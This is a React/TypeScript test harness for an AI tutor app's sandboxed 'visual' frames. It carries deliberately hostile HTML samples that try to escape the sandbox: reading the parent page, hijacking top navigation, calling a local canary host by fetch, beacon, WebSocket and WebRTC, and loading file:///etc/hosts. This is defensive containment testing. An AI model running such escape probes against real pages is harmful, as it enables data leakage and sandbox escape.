import { useEffect, useState } from "react";
import { Markdown } from "../lib/markdown.tsx";
import { LessonFigure } from "./LessonFigure.tsx";

// Only in dev, or in a build made with VITE_VISUAL_LAB=1. Each attempt aims at a local listener that logs whatever arrives.
const CANARY = import.meta.env.VITE_VISUAL_CANARY ?? "http://127.0.0.1:5999";
const STUN = import.meta.env.VITE_VISUAL_STUN ?? "127.0.0.1:5998";

const ATTACKS = `<title>Attacks that must fail</title>
<style>
  table { width: 100%; border-collapse: collapse; font-size: 12.5px; }
  td { padding: 3px 10px 3px 0; border-bottom: 1px solid var(--color-line); vertical-align: top; }
  .blocked { color: var(--color-known); } .ALLOWED { color: var(--color-danger); font-weight: 700; } .log { color: var(--color-ink-2); }
</style>
<table id="rows"></table>
<link rel="dns-prefetch" href="//lati-canary-prefetch.invalid">
<link rel="preconnect" href="http://lati-canary-preconnect.invalid">
<script>
var C = "${CANARY}", results = {};
function row(name, state, detail) {
  results[name] = state + (detail ? " (" + detail + ")" : "");
  var tr = document.getElementById("rows").insertRow();
  tr.insertCell().textContent = name;
  var cell = tr.insertCell(); cell.textContent = results[name]; cell.className = state === "see log" ? "log" : state;
}
function attempt(name, run) { try { row(name, "ALLOWED", String(run()).slice(0, 40)); } catch (e) { row(name, "blocked", e.name); } }
function later(name, promise) {
  var limit = new Promise(function (_, no) { setTimeout(function () { no({ name: "no answer" }); }, 3000); });
  return Promise.race([promise, limit]).then(function (v) { row(name, "ALLOWED", String(v).slice(0, 40)); }, function (e) { row(name, "blocked", (e && e.name) || "error"); });
}
function loads(tag, attr, extra) {
  return new Promise(function (yes, no) {
    var el = document.createElement(tag);
    for (var k in extra) el[k] = extra[k];
    el.onload = function () { yes("loaded"); }; el.onerror = function () { no({ name: "refused" }); };
    el[attr] = C + "/" + tag; document.head.appendChild(el);
  });
}

row("its origin", self.origin === "null" ? "blocked" : "ALLOWED", self.origin);
row("the app's bridge", typeof window.lati === "undefined" && typeof window.require === "undefined" && typeof window.process === "undefined" ? "blocked" : "ALLOWED", typeof window.lati);
attempt("read the app's page", function () { return window.parent.document.title; });
attempt("read the app's address", function () { return window.top.location.href; });
attempt("send the app elsewhere", function () { window.top.location = C + "/top-navigation"; return "navigating"; });
attempt("localStorage", function () { localStorage.setItem("lati-probe", "1"); return localStorage.length; });
attempt("sessionStorage", function () { sessionStorage.setItem("lati-probe", "1"); return sessionStorage.length; });
attempt("cookies", function () { document.cookie = "lati-probe=1"; return document.cookie || "set"; });
attempt("open a window", function () { var w = window.open(C + "/popup"); if (!w) throw { name: "no window" }; return "opened"; });
attempt("show an alert", function () { var t = performance.now(); alert("From a visual"); if (performance.now() - t < 300) throw { name: "ignored" }; return "shown"; });

var form = document.createElement("form"); form.method = "post"; form.action = C + "/form"; document.body.appendChild(form);
try { form.submit(); row("post a form", "see log"); } catch (e) { row("post a form", "blocked", e.name); }
var frame = document.createElement("iframe"); frame.src = C + "/frame"; frame.hidden = true; document.body.appendChild(frame); row("load a frame", "see log");
["_top", "_blank"].forEach(function (target) {
  var a = document.createElement("a"); a.href = C + "/link" + target; a.target = target; document.body.appendChild(a); a.click(); row("click a link to " + target, "see log");
});
var file = document.createElement("a"); file.href = "data:text/plain,from-a-visual"; file.download = "lati-visual-probe.txt"; document.body.appendChild(file); file.click(); row("download a file", "see log");
row("beacon", "see log", String(navigator.sendBeacon && navigator.sendBeacon(C + "/beacon", "x")));
row("DNS prefetch and preconnect", "see log");

Promise.all([
  later("fetch", fetch(C + "/fetch", { mode: "no-cors" }).then(function () { return "sent"; })),
  later("XMLHttpRequest", new Promise(function (yes, no) { var x = new XMLHttpRequest(); x.onload = function () { yes("sent"); }; x.onerror = function () { no({ name: "refused" }); }; x.open("GET", C + "/xhr"); x.send(); })),
  later("WebSocket", new Promise(function (yes, no) { var s = new WebSocket(C.replace("http", "ws") + "/socket"); s.onopen = function () { yes("open"); }; s.onerror = function () { no({ name: "refused" }); }; })),
  later("EventSource", new Promise(function (yes, no) { var s = new EventSource(C + "/events"); s.onopen = function () { yes("open"); }; s.onerror = function () { s.close(); no({ name: "refused" }); }; })),
  later("image", loads("img", "src")),
  later("script file", loads("script", "src")),
  later("style sheet", loads("link", "href", { rel: "stylesheet" })),
  later("worker", new Promise(function (yes, no) { var w = new Worker(URL.createObjectURL(new Blob(["fetch('" + C + "/worker');postMessage(1)"]))); w.onmessage = function () { yes("ran"); }; w.onerror = function () { no({ name: "refused" }); }; })),
  later("service worker", new Promise(function (yes, no) { navigator.serviceWorker.register("sw.js").then(function () { yes("registered"); }, no); })),
  later("IndexedDB", new Promise(function (yes, no) { var r = indexedDB.open("lati-probe"); r.onsuccess = function () { yes("opened"); }; r.onerror = function () { no({ name: "refused" }); }; })),
  new Promise(function (done) {
    var found = [];
    try {
      var pc = new RTCPeerConnection({ iceServers: [{ urls: ["stun:${STUN}", "stun:lati-canary-stun.invalid:3478"] }, { urls: C.replace("http://", "turn:") + "?transport=tcp", username: "lesson", credential: "secret" }] });
      pc.onicecandidate = function (e) { if (e.candidate) found.push(e.candidate.type); };
      pc.createDataChannel("probe");
      pc.createOffer().then(function (offer) { return pc.setLocalDescription(offer); });
      setTimeout(function () { row("WebRTC", found.indexOf("srflx") < 0 ? "see log" : "ALLOWED", found.length + " candidates: " + found.join(" ")); done(); }, 2500);
    } catch (e) { row("WebRTC", "blocked", e.name); done(); }
  }),
]).then(function () { parent.postMessage({ latiProbe: results }, "*"); });
</script>
`;

// A nested frame is a fresh page: anything removed from the visual's own page is back in it.
const CALL = `var pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:${STUN}" }] }); pc.createDataChannel("x"); pc.createOffer().then(function (o) { pc.setLocalDescription(o); });`;
const NESTED = `<title>WebRTC from nested frames</title>
<p>Three nested frames each try to send a packet. See the listener's log.</p>
<iframe srcdoc='<script>${CALL}</script>'></iframe>
<div id="host"></div>
<script>
  var page = ${JSON.stringify(`<script>${CALL}</script>`).replaceAll("</", "<\\/")};
  var made = document.createElement("iframe"); made.srcdoc = page; document.body.appendChild(made);
  var hidden = document.getElementById("host").attachShadow({ mode: "closed" }); hidden.innerHTML = "<iframe></iframe>"; hidden.firstChild.srcdoc = page;
  setTimeout(function () { parent.postMessage({ latiProbe: { "nested frames left in the page": String(window.length), "WebRTC in this page": typeof RTCPeerConnection } }, "*"); }, 1500);
</script>
`;

const later = (body: string) => `<p>Still here for a moment…</p><script>setTimeout(function () { ${body} }, 1500);</script>`;
const cases: { name: string; title: string; html: string }[] = [
  { name: "Attacks", title: "Attacks that must fail", html: ATTACKS },
  { name: "Nested", title: "WebRTC from nested frames", html: NESTED },
  { name: "Leaves", title: "Sends its own frame to a website", html: later(`location.href = "${CANARY}/self-navigation?lesson=secret";`) },
  { name: "Opens a file", title: "Sends its own frame to a file", html: later(`location.href = "file:///etc/hosts";`) },
  { name: "Reloads", title: "Reloads its own frame", html: later("location.reload();") },
  { name: "Throws", title: "Breaks while loading", html: `<p>Before the error.</p><script>throw new Error("from a visual");</script>` },
  { name: "Hangs", title: "Never stops working", html: later("for (;;) {}") },
  { name: "Empty", title: "Shows nothing", html: "<script>void 0;</script>" },
  { name: "Grows", title: "Always taller than its window", html: `<div style="height: calc(100vh + 40px); background: var(--color-accent-soft)">Taller than its own window, whatever its size.</div>` },
  { name: "Flickers", title: "Resizes itself all the time", html: `<div id="box" style="background: var(--color-accent-soft)">Changes height thirty times a second.</div><script>var n = 0; setInterval(function () { document.getElementById("box").style.height = (80 + (n++ % 2) * 60) + "px"; }, 30);</script>` },
  { name: "Tall", title: "Longer than the limit", html: Array.from({ length: 40 }, (_, i) => `<p>Line ${i + 1} of 40.</p>`).join("") },
];

// What real models wrote from the tutor brief: one file per reply, kept exactly as it came back.
const generated = Object.entries(import.meta.glob<string>("../../../../prototypes/visuals/generated/**/*.md", { query: "?raw", import: "default", eager: true }))
  .map(([path, reply]) => ({ name: path.slice(path.indexOf("generated/") + 10, -3), reply }))
  .sort((a, b) => a.name.localeCompare(b.name));

/** Model-written visuals, shown through the same path as a lesson. */
export function GeneratedVisuals() {
  const [picked, pick] = useState(0);
  const shown = generated[picked];
  if (!shown) return null;
  return <section data-generated className="mt-10 border-t border-line pt-6">
    <h2 className="mb-3 font-reading text-2xl">Written by the tutor's models</h2>
    <div className="flex flex-wrap gap-1">
      {generated.map(({ name }, i) => <button key={name} type="button" aria-pressed={i === picked} onClick={() => pick(i)}
        className="rounded-lg px-3 py-1.5 text-[13px] text-ink-2 hover:bg-raised aria-pressed:bg-accent-soft aria-pressed:text-accent">{name}</button>)}
    </div>
    <div data-generated-name={shown.name}><Markdown key={shown.name} text={shown.reply} /></div>
  </section>;
}

/** Hostile and broken visuals, plus a replay of the sample arriving as streamed text. */
export function VisualLab({ sample }: { sample: string }) {
  const [picked, pick] = useState<number | null>(null);
  const [report, setReport] = useState<string[]>([]);
  const [stream, setStream] = useState<{ text: string; live: boolean } | null>(null);
  useEffect(() => {
    const note = (line: string) => setReport((lines) => [...lines, line]);
    const onMessage = (event: MessageEvent) => {
      if (event.data?.latiProbe) note(JSON.stringify(event.data.latiProbe, null, 1));
    };
    const onBlocked = (event: SecurityPolicyViolationEvent) => note(`The app's rules refused ${event.effectiveDirective} ${event.blockedURI}`);
    window.addEventListener("message", onMessage);
    document.addEventListener("securitypolicyviolation", onBlocked);
    return () => {
      window.removeEventListener("message", onMessage);
      document.removeEventListener("securitypolicyviolation", onBlocked);
    };
  }, []);

  const replay = () => {
    const whole = "The slope says how much the line climbs for each step to the right.\n\n```lati-html\n" + sample + "```\n\nNow try a negative slope.";
    let end = 0;
    const timer = setInterval(() => {
      end = Math.min(whole.length, end + 24);
      setStream({ text: whole.slice(0, end), live: end < whole.length });
      if (end === whole.length) clearInterval(timer);
    }, 40);
  };
  const test = picked === null ? null : cases[picked]!;

  return <section data-visual-lab className="mt-10 border-t border-line pt-6">
    <h2 className="mb-3 font-reading text-2xl">Visual frame lab</h2>
    <div className="flex flex-wrap gap-1">
      {cases.map(({ name }, i) => <button key={name} type="button" aria-pressed={i === picked} onClick={() => { setReport([]); pick(i); }}
        className="rounded-lg px-3 py-1.5 text-[13px] text-ink-2 hover:bg-raised aria-pressed:bg-accent-soft aria-pressed:text-accent">{name}</button>)}
      <button type="button" className="rounded-lg px-3 py-1.5 text-[13px] text-ink-2 hover:bg-raised" onClick={replay}>Stream the sample</button>
    </div>
    {test && <LessonFigure key={picked} data={{ type: "html", title: test.title, html: test.html }} />}
    {report.length > 0 && <pre data-probe className="selectable overflow-x-auto rounded-xl bg-raised p-4 font-mono text-[12px] whitespace-pre-wrap">{report.join("\n")}</pre>}
    {stream && <div data-stream={stream.live ? "live" : "done"} className="mt-6"><Markdown text={stream.text} className={stream.live ? "caret" : ""} /></div>}
  </section>;
}
